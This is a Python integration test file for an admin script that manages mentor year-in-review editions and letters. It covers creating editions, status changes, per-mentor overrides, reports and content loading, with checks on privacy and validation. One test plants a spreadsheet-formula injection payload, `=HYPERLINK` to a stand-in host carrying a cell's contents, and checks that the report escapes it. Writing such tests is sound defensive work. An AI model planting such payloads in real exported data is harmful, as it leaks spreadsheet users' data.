"""`scripts/wrap_edition.py` against the database (decision 379)."""

from __future__ import annotations

import datetime as dt
import random
import uuid
from collections.abc import AsyncIterator, Sequence
from typing import Any

import pytest
import pytest_asyncio
import yaml
from scripts import wrap_edition as script
from sqlalchemy import text
from sqlalchemy.ext.asyncio import AsyncEngine
from tests.integration.factories import add_session

from app.infra.etl.cli import EXIT_OK, EXIT_REFUSED
from conftest import add_user

pytestmark = [pytest.mark.db, pytest.mark.asyncio]

NOW = dt.datetime(2026, 12, 18, 9, 0, tzinfo=dt.UTC)


APP = "https://app.example.test"
#: A mentor who never opened their letter and was never emailed: the report's
#: four progress columns and its email column, all blank.
UNTOUCHED = "," * 5


async def call(engine: AsyncEngine, *argv: str, now: dt.datetime = NOW) -> int:
    return await script.run(engine, script.parser().parse_args(argv), now=now, app_base_url=APP)


async def edition_row(engine: AsyncEngine, key: str) -> dict[str, Any] | None:
    async with engine.connect() as conn:
        row = (
            (await conn.execute(text("SELECT * FROM wrap_editions WHERE key = :k"), {"k": key}))
            .mappings()
            .first()
        )
    return dict(row) if row else None


class Fresh:
    """A key and a year no other edition uses; the edition is deleted after."""

    def __init__(self, key: str, year: int) -> None:
        self.key, self.year = key, year

    def create(self, *extra: str) -> Sequence[str]:
        return (
            "create", "--key", self.key, "--kind", "platform", "--year", str(self.year),
            "--audience", "approved_mentor", "--design", "v2", *extra,
        )  # fmt: skip


@pytest_asyncio.fixture
async def fresh(db_engine: AsyncEngine) -> AsyncIterator[Fresh]:
    async with db_engine.connect() as conn:
        used = set(
            (await conn.execute(text("SELECT year FROM wrap_editions WHERE kind = 'platform'")))
            .scalars()
            .all()
        )
    year = random.choice([y for y in range(2021, 2101) if y not in used])  # noqa: S311
    made = Fresh(f"t_{uuid.uuid4().hex[:12]}", year)
    yield made
    async with db_engine.begin() as conn:
        await conn.execute(text("DELETE FROM wrap_editions WHERE key = :k"), {"k": made.key})


async def created(engine: AsyncEngine, fresh: Fresh) -> dict[str, Any]:
    assert await call(engine, *fresh.create()) == EXIT_OK
    row = await edition_row(engine, fresh.key)
    assert row is not None
    return row


# --------------------------------------------------------------------------
# create
# --------------------------------------------------------------------------


async def test_create_makes_a_draft_over_the_calendar_year(
    db_engine: AsyncEngine, fresh: Fresh
) -> None:
    row = await created(db_engine, fresh)

    assert row["status"] == "draft"
    assert row["kind"] == "platform"
    assert row["audience_rule"] == "approved_mentor"
    assert row["window_start"] == dt.datetime(fresh.year, 1, 1, tzinfo=dt.UTC)
    assert row["window_end"] == dt.datetime(fresh.year + 1, 1, 1, tzinfo=dt.UTC)
    assert row["flags"] == {} and row["content"] == {} and row["live_at"] is None


async def test_create_takes_a_window(db_engine: AsyncEngine, fresh: Fresh) -> None:
    code = await call(
        db_engine, *fresh.create("--window-start", f"{fresh.year}-02-01", "--window-end",
                                 f"{fresh.year}-12-01"),
    )  # fmt: skip

    assert code == EXIT_OK
    row = await edition_row(db_engine, fresh.key)
    assert row is not None
    assert row["window_start"] == dt.datetime(fresh.year, 2, 1, tzinfo=dt.UTC)


async def test_create_refuses_a_taken_key_or_kind_and_year(
    db_engine: AsyncEngine, fresh: Fresh, capsys: pytest.CaptureFixture[str]
) -> None:
    await created(db_engine, fresh)

    same_year = Fresh(f"{fresh.key}_b", fresh.year)
    assert await call(db_engine, *same_year.create()) == EXIT_REFUSED
    assert "refused" in capsys.readouterr().out
    assert await edition_row(db_engine, same_year.key) is None


async def test_create_refuses_an_empty_window(db_engine: AsyncEngine, fresh: Fresh) -> None:
    code = await call(
        db_engine, *fresh.create("--window-start", f"{fresh.year}-06-01", "--window-end",
                                 f"{fresh.year}-06-01"),
    )  # fmt: skip

    assert code == EXIT_REFUSED
    assert await edition_row(db_engine, fresh.key) is None


# --------------------------------------------------------------------------
# status
# --------------------------------------------------------------------------


async def test_status_prints_the_edition_and_its_switches(
    db_engine: AsyncEngine, fresh: Fresh, capsys: pytest.CaptureFixture[str]
) -> None:
    await created(db_engine, fresh)
    capsys.readouterr()

    assert await call(db_engine, "status", "--edition", fresh.key) == EXIT_OK

    out = capsys.readouterr().out
    assert f"edition        {fresh.key}" in out
    assert "status         draft" in out
    assert "entry_banner          off" in out
    assert "quizzes               on" in out
    assert "slide_seconds         6" in out


async def test_going_live_records_the_time_once(db_engine: AsyncEngine, fresh: Fresh) -> None:
    await created(db_engine, fresh)
    later = NOW + dt.timedelta(days=3)

    for target, now in (("preview", NOW), ("live", NOW), ("archived", later)):
        assert await call(db_engine, "status", "--edition", fresh.key, "--to", target, now=now) == 0

    row = await edition_row(db_engine, fresh.key)
    assert row is not None
    assert row["status"] == "archived"
    assert row["live_at"] == NOW


async def test_a_move_the_plan_does_not_allow_writes_nothing(
    db_engine: AsyncEngine, fresh: Fresh
) -> None:
    await created(db_engine, fresh)

    assert await call(db_engine, "status", "--edition", fresh.key, "--to", "live") == EXIT_REFUSED

    row = await edition_row(db_engine, fresh.key)
    assert row is not None
    assert row["status"] == "draft" and row["live_at"] is None


async def test_an_unknown_edition_is_refused(db_engine: AsyncEngine) -> None:
    assert await call(db_engine, "status", "--edition", "no_such_edition") == EXIT_REFUSED
    assert await call(db_engine, "set-flag", "--edition", "no_such_edition", "quizzes=off") == 1


# --------------------------------------------------------------------------
# set-flag
# --------------------------------------------------------------------------


async def test_set_flag_stores_only_what_changed_and_keeps_earlier_switches(
    db_engine: AsyncEngine, fresh: Fresh
) -> None:
    await created(db_engine, fresh)

    assert await call(db_engine, "set-flag", "--edition", fresh.key, "quizzes=off") == EXIT_OK
    assert (
        await call(
            db_engine, "set-flag", "--edition", fresh.key, "slide_seconds=8", "scenes.rating=off"
        )
        == EXIT_OK
    )

    row = await edition_row(db_engine, fresh.key)
    assert row is not None
    assert row["flags"] == {
        "quizzes": False,
        "slide_seconds": 8,
        "scenes": {"rating": {"enabled": False}},
    }


# --------------------------------------------------------------------------
# override
# --------------------------------------------------------------------------


async def overrides(engine: AsyncEngine, mentor: uuid.UUID) -> dict[str, Any] | None:
    async with engine.connect() as conn:
        row = (
            (
                await conn.execute(
                    text("SELECT * FROM mentor_wrap_overrides WHERE mentor_id = :m"), {"m": mentor}
                )
            )
            .mappings()
            .first()
        )
    return dict(row) if row else None


async def test_override_hides_shows_and_excludes_keeping_what_is_not_given(
    db_engine: AsyncEngine, fresh: Fresh
) -> None:
    await created(db_engine, fresh)
    async with db_engine.begin() as conn:
        mentor = await add_user(conn, f"wrap-{uuid.uuid4()}@example.test", primary_role="mentor")
    base = ("override", "--edition", fresh.key, "--mentor", str(mentor))

    assert (
        await call(db_engine, *base, "--hide", "rating", "--hide", "quiz_1", "--note", "asked") == 0
    )
    assert await call(db_engine, *base, "--exclude") == EXIT_OK
    # Showing a scene keeps the exclusion and the note it was not given.
    assert await call(db_engine, *base, "--show", "quiz_1") == EXIT_OK

    row = await overrides(db_engine, mentor)
    assert row is not None
    assert row["hide_scenes"] == ["rating"]
    assert row["excluded"] is True
    assert row["note"] == "asked"

    assert await call(db_engine, *base, "--include") == EXIT_OK
    row = await overrides(db_engine, mentor)
    assert row is not None
    assert row["excluded"] is False and row["hide_scenes"] == ["rating"]


async def test_override_refuses_a_scene_hidden_and_shown_at_once(
    db_engine: AsyncEngine, fresh: Fresh
) -> None:
    await created(db_engine, fresh)
    async with db_engine.begin() as conn:
        mentor = await add_user(conn, f"wrap-{uuid.uuid4()}@example.test", primary_role="mentor")

    code = await call(
        db_engine, "override", "--edition", fresh.key, "--mentor", str(mentor),
        "--hide", "rating", "--show", "rating",
    )  # fmt: skip

    assert code == EXIT_REFUSED
    assert await overrides(db_engine, mentor) is None


async def test_override_refuses_an_unknown_mentor(db_engine: AsyncEngine, fresh: Fresh) -> None:
    await created(db_engine, fresh)
    nobody = uuid.uuid4()

    code = await call(db_engine, "override", "--edition", fresh.key, "--mentor", str(nobody))

    assert code == EXIT_REFUSED
    assert await overrides(db_engine, nobody) is None


# --------------------------------------------------------------------------
# report
# --------------------------------------------------------------------------


@pytest_asyncio.fixture(name="letter")
async def letter_fixture(db_engine: AsyncEngine) -> AsyncIterator[str]:
    """A mentor letter edition over March 2019, which no other fixture writes
    sessions into; deleted after."""
    async with db_engine.connect() as conn:
        used = set(
            (
                await conn.execute(
                    text("SELECT year FROM wrap_editions WHERE kind = 'mentor_letter'")
                )
            )
            .scalars()
            .all()
        )
    year = random.choice([y for y in range(2021, 2101) if y not in used])  # noqa: S311
    key = f"t_{uuid.uuid4().hex[:12]}"
    created = await call(
        db_engine,
        "create", "--key", key, "--kind", "mentor_letter", "--year", str(year),
        "--audience", "held_session", "--design", "v2",
        "--window-start", "2019-03-01", "--window-end", "2019-04-01",
    )  # fmt: skip
    assert created == EXIT_OK
    yield key
    async with db_engine.begin() as conn:
        await conn.execute(text("DELETE FROM wrap_editions WHERE key = :k"), {"k": key})


async def held_in_march(
    engine: AsyncEngine, *, reviewed: str | None = None, wednesdays: int = 1
) -> tuple[uuid.UUID, str]:
    """A mentor with one session held in March 2019, its mentee named
    something the report must never print; with ``reviewed``, the mentee's
    published review of them. ``wednesdays``: that many sessions, a week
    apart, so the week has a clear favourite day from 3."""
    mentee_name = f"Zeb{uuid.uuid4().hex[:6]}"
    async with engine.begin() as conn:
        mentor = await add_user(
            conn, f"wrap-report-{uuid.uuid4()}@example.test", first_name="Goodness",
            primary_role="mentor", timezone="Africa/Lagos",
            # Joined (and, with no approval on record, approved) in 2019: a
            # Founding Mentor in every edition year the fixture picks.
            created_at=dt.datetime(2019, 1, 2, tzinfo=dt.UTC),
        )  # fmt: skip
        mentee = await add_user(
            conn, f"wrap-report-{uuid.uuid4()}@example.test", first_name=mentee_name
        )
    for week in range(wednesdays):
        await add_session(
            engine, mentor, mentee=mentee, minutes=60,
            starts_at=dt.datetime(2019, 3, 6 + 7 * week, 10, tzinfo=dt.UTC),
        )  # fmt: skip
    if reviewed is not None:
        async with engine.begin() as conn:
            await conn.execute(
                text(
                    "INSERT INTO reviews (reviewed_by, reviewed_for, communication_rating, "
                    "knowledge_rating, practicality_rating, support_rating, valuable_rating, "
                    "overall_rating, nps_recommend_score, public_review, created_at) "
                    "VALUES (:by, :for_, 3, 3, 3, 3, 3, 5, 9, :w, :at)"
                ),
                {
                    "by": mentee,
                    "for_": mentor,
                    "w": reviewed,
                    "at": dt.datetime(2019, 3, 20, tzinfo=dt.UTC),
                },
            )
    return mentor, mentee_name


async def test_report_lists_each_letter_mentor_marking_an_exclusion(
    db_engine: AsyncEngine, letter: str, capsys: pytest.CaptureFixture[str]
) -> None:
    kept, kept_mentee = await held_in_march(db_engine)
    dropped, _ = await held_in_march(db_engine)
    assert await call(
        db_engine, "override", "--edition", letter, "--mentor", str(dropped),
        "--exclude", "--hide", "rating",
    ) == EXIT_OK  # fmt: skip
    capsys.readouterr()

    assert await call(db_engine, "report", "--edition", letter) == EXIT_OK

    lines = capsys.readouterr().out.splitlines()
    assert lines[0].startswith(
        "mentor_id,first_name,handle,excluded,hidden_scenes,scenes,has_content,time_zone"
    )
    rows = {line.split(",")[0]: line.split(",") for line in lines[1:]}
    assert set(rows) == {str(kept), str(dropped)}
    assert rows[str(kept)][3:5] == ["off", ""]
    assert rows[str(kept)][6:11] == ["off", "Africa/Lagos", "1", "60", "1"]
    assert rows[str(dropped)][3:5] == ["on", "rating"]
    # No words loaded: nothing to fill, so nothing to name.
    assert rows[str(kept)][-1] == ""
    assert kept_mentee not in "\n".join(lines)


async def test_report_quotes_lists_reviews_the_pm_may_quote_without_the_reviewer(
    db_engine: AsyncEngine, letter: str, capsys: pytest.CaptureFixture[str]
) -> None:
    words = "Goodness walked me through every line of my statement of purpose."
    mentor, mentee_name = await held_in_march(db_engine, reviewed=words)
    capsys.readouterr()

    assert await call(db_engine, "report", "--edition", letter, "--quotes") == EXIT_OK

    out = capsys.readouterr().out
    assert out.splitlines()[0] == "mentor_id,first_name,review_id,recommend_score,written,text"
    assert f"{mentor},Goodness," in out and words in out
    assert mentee_name not in out


async def test_report_quotes_of_a_platform_edition_is_refused(
    db_engine: AsyncEngine, fresh: Fresh, capsys: pytest.CaptureFixture[str]
) -> None:
    await created(db_engine, fresh)
    capsys.readouterr()

    code = await call(db_engine, "report", "--edition", fresh.key, "--quotes")

    assert code == EXIT_REFUSED
    assert "--quotes" in capsys.readouterr().out


async def test_report_of_a_platform_edition_prints_held_beside_both_booked_counts(
    db_engine: AsyncEngine, fresh: Fresh, capsys: pytest.CaptureFixture[str]
) -> None:
    day = dt.datetime(1979, 6, 5, tzinfo=dt.UTC)
    assert await call(
        db_engine, *fresh.create("--window-start", "1979-06-05", "--window-end", "1979-06-06")
    ) == EXIT_OK  # fmt: skip
    capsys.readouterr()
    before = await call(db_engine, "report", "--edition", fresh.key)
    first = dict(line.split(maxsplit=1) for line in capsys.readouterr().out.splitlines())
    mentor, mentee_name = await held_in_march(db_engine)
    async with db_engine.begin() as conn:
        mentee = await conn.scalar(
            text("SELECT mentee_id FROM sessions WHERE mentor_id = :m"), {"m": mentor}
        )
    for status in ("completed", "declined", "pending_mentor_approval"):
        made = await add_session(
            db_engine, mentor, mentee=mentee, status=status, participant=status == "completed",
            starts_at=day + dt.timedelta(hours=9),
        )  # fmt: skip
        async with db_engine.begin() as conn:
            await conn.execute(
                text("UPDATE sessions SET created_at = :at WHERE id = :s"), {"at": day, "s": made}
            )

    assert before == EXIT_OK
    assert await call(db_engine, "report", "--edition", fresh.key) == EXIT_OK

    out = capsys.readouterr().out
    lines = dict(line.split(maxsplit=1) for line in out.splitlines())
    assert int(lines["held"]) - int(first["held"]) == 1
    assert int(lines["booked_every_request"]) - int(first["booked_every_request"]) == 3
    assert int(lines["booked_went_ahead"]) - int(first["booked_went_ahead"]) == 2
    assert mentee_name not in out


async def test_report_quotes_cannot_run_as_a_spreadsheet_formula(
    db_engine: AsyncEngine, letter: str, capsys: pytest.CaptureFixture[str]
) -> None:
    words = '=HYPERLINK("http://example.test/?"&A2,"Goodness was wonderful, truly the best")'
    await held_in_march(db_engine, reviewed=words)
    capsys.readouterr()

    assert await call(db_engine, "report", "--edition", letter, "--quotes") == EXIT_OK

    assert "'=HYPERLINK(" in capsys.readouterr().out


# --------------------------------------------------------------------------
# load-content
# --------------------------------------------------------------------------


def content_file(letter: str, mentor: uuid.UUID, **entry: Any) -> dict[str, Any]:
    return {
        "edition": letter,
        "content_version": 3,
        "defaults": {
            "comparison": {"closing": "That is {comparison_count} lectures of your own."},
            "letter": ["To whom it may concern,", "I recommend {first_name}.", "Truly."],
            "ps": "P.S. {goals.sessions} sessions in 2027.",
            "carousel_post": "My letter: {profile_link}",
            "banner_body": "EduFurther wrote you a letter.",
        },
        "mentors": [
            {
                "mentor_id": str(mentor),
                **entry,
            }
        ],
    }


async def load(engine: AsyncEngine, tmp_path: Any, letter: str, raw: dict[str, Any]) -> int:
    path = tmp_path / "content.yaml"
    path.write_text(yaml.safe_dump(raw), encoding="utf-8")
    return await call(engine, "load-content", "--edition", letter, "--file", str(path))


async def stored(engine: AsyncEngine, letter: str) -> dict[str, Any]:
    async with engine.connect() as conn:
        rows = (
            await conn.execute(
                text(
                    "SELECT c.mentor_id, c.content, c.content_version FROM mentor_wrap_content c "
                    "JOIN wrap_editions e ON e.id = c.edition_id WHERE e.key = :k"
                ),
                {"k": letter},
            )
        ).all()
    return {str(row.mentor_id): (row.content, row.content_version) for row in rows}


async def test_load_content_stores_each_mentor_s_words(
    db_engine: AsyncEngine, letter: str, tmp_path: Any, capsys: pytest.CaptureFixture[str]
) -> None:
    mentor, mentee_name = await held_in_march(db_engine)

    assert await load(db_engine, tmp_path, letter, content_file(letter, mentor)) == EXIT_OK

    rows = await stored(db_engine, letter)
    content, version = rows[str(mentor)]
    assert version == "3" and "archetype" not in content
    assert content["letter"][1] == "I recommend {first_name}."
    assert mentee_name not in str(content)
    edition = await edition_row(db_engine, letter)
    assert edition is not None and edition["content_version"] == "3"
    assert "loaded         1 mentor(s), version 3" in capsys.readouterr().out


async def test_a_second_load_replaces_the_first_in_full(
    db_engine: AsyncEngine, letter: str, tmp_path: Any
) -> None:
    first, _ = await held_in_march(db_engine)
    second, _ = await held_in_march(db_engine)
    assert await load(db_engine, tmp_path, letter, content_file(letter, first)) == EXIT_OK

    assert await load(db_engine, tmp_path, letter, content_file(letter, second)) == EXIT_OK

    assert set(await stored(db_engine, letter)) == {str(second)}


async def test_a_refused_file_writes_nothing_and_names_every_reason(
    db_engine: AsyncEngine, letter: str, tmp_path: Any, capsys: pytest.CaptureFixture[str]
) -> None:
    mentor, _ = await held_in_march(db_engine)
    assert await load(db_engine, tmp_path, letter, content_file(letter, mentor)) == EXIT_OK
    outsider = uuid.uuid4()
    raw = content_file(letter, mentor, personal_line="You gave {share_pct}% of it.")
    raw["mentors"].append({**raw["mentors"][0], "mentor_id": str(outsider)})
    raw["mentors"][1].pop("personal_line")
    capsys.readouterr()

    assert await load(db_engine, tmp_path, letter, raw) == EXIT_REFUSED

    out = capsys.readouterr().out
    assert "2 problem(s), nothing loaded" in out
    assert f"mentor {outsider}: not in the letter audience" in out
    # One session is a light year, and a light mentor has no share.
    assert "{share_pct} has no value for this mentor" in out
    assert set(await stored(db_engine, letter)) == {str(mentor)}


async def test_a_quote_must_be_a_published_review_of_that_mentor(
    db_engine: AsyncEngine, letter: str, tmp_path: Any, capsys: pytest.CaptureFixture[str]
) -> None:
    words = "Goodness walked me through every line of my statement of purpose."
    mentor, _ = await held_in_march(db_engine, reviewed=words)
    other, _ = await held_in_march(db_engine, reviewed=words)
    async with db_engine.connect() as conn:
        theirs = (
            await conn.execute(text("SELECT id FROM reviews WHERE reviewed_for = :m"), {"m": other})
        ).scalar_one()
        mine = (
            await conn.execute(
                text("SELECT id FROM reviews WHERE reviewed_for = :m"), {"m": mentor}
            )
        ).scalar_one()
    good = content_file(letter, mentor, quote_review_ids=[str(mine)])
    assert await load(db_engine, tmp_path, letter, good) == EXIT_OK
    capsys.readouterr()

    bad = content_file(letter, mentor, quote_review_ids=[str(theirs)])
    assert await load(db_engine, tmp_path, letter, bad) == EXIT_REFUSED

    assert f"review {theirs} is not a published review of theirs" in capsys.readouterr().out


async def test_load_content_needs_the_app_address_for_the_profile_link(
    db_engine: AsyncEngine, letter: str, tmp_path: Any
) -> None:
    mentor, _ = await held_in_march(db_engine)
    path = tmp_path / "content.yaml"
    path.write_text(yaml.safe_dump(content_file(letter, mentor)), encoding="utf-8")
    args = script.parser().parse_args(["load-content", "--edition", letter, "--file", str(path)])

    assert await script.run(db_engine, args, now=NOW, app_base_url=None) == EXIT_REFUSED
    assert await stored(db_engine, letter) == {}


async def test_report_shows_each_mentor_s_final_scenes(
    db_engine: AsyncEngine, letter: str, tmp_path: Any, capsys: pytest.CaptureFixture[str]
) -> None:
    mentor, _ = await held_in_march(db_engine)
    await load(db_engine, tmp_path, letter, content_file(letter, mentor))
    capsys.readouterr()

    assert await call(db_engine, "report", "--edition", letter) == EXIT_OK

    row = next(
        line for line in capsys.readouterr().out.splitlines() if line.startswith(str(mentor))
    )
    # A light year: no share, no topic, no review, no archetype; words loaded.
    assert (
        ",envelope member_since contents minutes reach momentum rhythm recap goals letter,on,"
        in row
    )
    # Tier, archetype and the three badges (one session has its day page and
    # day stamp since 17 Dec); the words fill.
    # All time 1 session, 1 mentee, 2 months; no no-show column since 15 Dec.
    assert row.endswith(",1,1,2,light,,founding_mentor,first_light,midweek_mvp" + UNTOUCHED + ",")


async def test_report_names_stored_words_the_live_figures_no_longer_fill(
    db_engine: AsyncEngine, letter: str, tmp_path: Any, capsys: pytest.CaptureFixture[str]
) -> None:
    mentor, _ = await held_in_march(db_engine)
    await load(db_engine, tmp_path, letter, content_file(letter, mentor))
    # Words loaded before the top percent was retired still name it.
    async with db_engine.begin() as conn:
        await conn.execute(
            text(
                "UPDATE mentor_wrap_content SET content = jsonb_set(content, '{letter,1}', "
                "'\"Top {top_pct}%.\"') WHERE mentor_id = :m"
            ),
            {"m": mentor},
        )
    capsys.readouterr()

    assert await call(db_engine, "report", "--edition", letter) == EXIT_OK

    row = next(
        line for line in capsys.readouterr().out.splitlines() if line.startswith(str(mentor))
    )
    assert row.endswith(",midweek_mvp" + UNTOUCHED + ",{top_pct} has no value for this mentor")


async def test_report_names_stored_words_it_cannot_read_and_still_lists_everyone(
    db_engine: AsyncEngine, letter: str, tmp_path: Any, capsys: pytest.CaptureFixture[str]
) -> None:
    mentor, _ = await held_in_march(db_engine)
    other, _ = await held_in_march(db_engine)
    await load(db_engine, tmp_path, letter, content_file(letter, mentor))
    # Words loaded before a key became required lack it.
    async with db_engine.begin() as conn:
        await conn.execute(
            text(
                "UPDATE mentor_wrap_content SET content = content - 'banner_body' "
                "WHERE mentor_id = :m"
            ),
            {"m": mentor},
        )
    capsys.readouterr()

    assert await call(db_engine, "report", "--edition", letter) == EXIT_OK

    rows = {line.split(",")[0]: line for line in capsys.readouterr().out.splitlines()}
    assert rows[str(mentor)].endswith(
        ",midweek_mvp" + UNTOUCHED + ",cannot read the stored words: 'banner_body'"
    )
    assert str(other) in rows


async def test_report_without_the_app_address_says_the_words_are_unchecked(
    db_engine: AsyncEngine, letter: str, tmp_path: Any, capsys: pytest.CaptureFixture[str]
) -> None:
    mentor, _ = await held_in_march(db_engine)
    await load(db_engine, tmp_path, letter, content_file(letter, mentor))
    capsys.readouterr()
    args = script.parser().parse_args(["report", "--edition", letter])

    assert await script.run(db_engine, args, now=NOW, app_base_url=None) == EXIT_OK

    row = next(
        line for line in capsys.readouterr().out.splitlines() if line.startswith(str(mentor))
    )
    assert row.endswith(",midweek_mvp" + UNTOUCHED + ",unchecked: APP_BASE_URL is not set")


async def test_a_platform_quote_must_be_a_published_review(
    db_engine: AsyncEngine, letter: str, tmp_path: Any, capsys: pytest.CaptureFixture[str]
) -> None:
    mentor, _ = await held_in_march(db_engine)
    raw = content_file(letter, mentor)
    unknown = uuid.uuid4()
    raw["platform"] = {"wins": 8, "quote_review_ids": [str(unknown)]}
    capsys.readouterr()

    assert await load(db_engine, tmp_path, letter, raw) == EXIT_REFUSED

    assert f"platform: review {unknown} is not a published review" in capsys.readouterr().out


async def test_a_ps_naming_a_hidden_figure_is_refused_at_load(
    db_engine: AsyncEngine, letter: str, tmp_path: Any, capsys: pytest.CaptureFixture[str]
) -> None:
    mentor, _ = await held_in_march(db_engine)
    raw = content_file(letter, mentor)
    raw["defaults"]["ps"] = "P.S. Rated {rating}, aiming for {goals.sessions}."
    capsys.readouterr()

    assert await load(db_engine, tmp_path, letter, raw) == EXIT_REFUSED

    assert "{rating} has no value for this mentor" in capsys.readouterr().out


async def test_a_letter_body_over_the_word_limit_is_refused_at_load(
    db_engine: AsyncEngine, letter: str, tmp_path: Any, capsys: pytest.CaptureFixture[str]
) -> None:
    mentor, _ = await held_in_march(db_engine)
    raw = content_file(letter, mentor, personal_line=" ".join(["word"] * 132))
    capsys.readouterr()

    assert await load(db_engine, tmp_path, letter, raw) == EXIT_REFUSED

    # 132 and the three paragraphs' 9 words, one over; the P.S. is not counted.
    assert "the letter body is 141 words; at most 140" in capsys.readouterr().out
    assert await stored(db_engine, letter) == {}


async def test_a_picked_review_with_no_words_is_refused_at_load(
    db_engine: AsyncEngine, letter: str, tmp_path: Any, capsys: pytest.CaptureFixture[str]
) -> None:
    mentor, _ = await held_in_march(db_engine, reviewed="   ")
    async with db_engine.connect() as conn:
        review = str(
            await conn.scalar(text("SELECT id FROM reviews WHERE reviewed_for = :m"), {"m": mentor})
        )
    capsys.readouterr()

    raw = content_file(letter, mentor, quote_review_ids=[review])
    assert await load(db_engine, tmp_path, letter, raw) == EXIT_REFUSED

    assert f"quote {review} has no words, or was written after the window" in (
        capsys.readouterr().out
    )
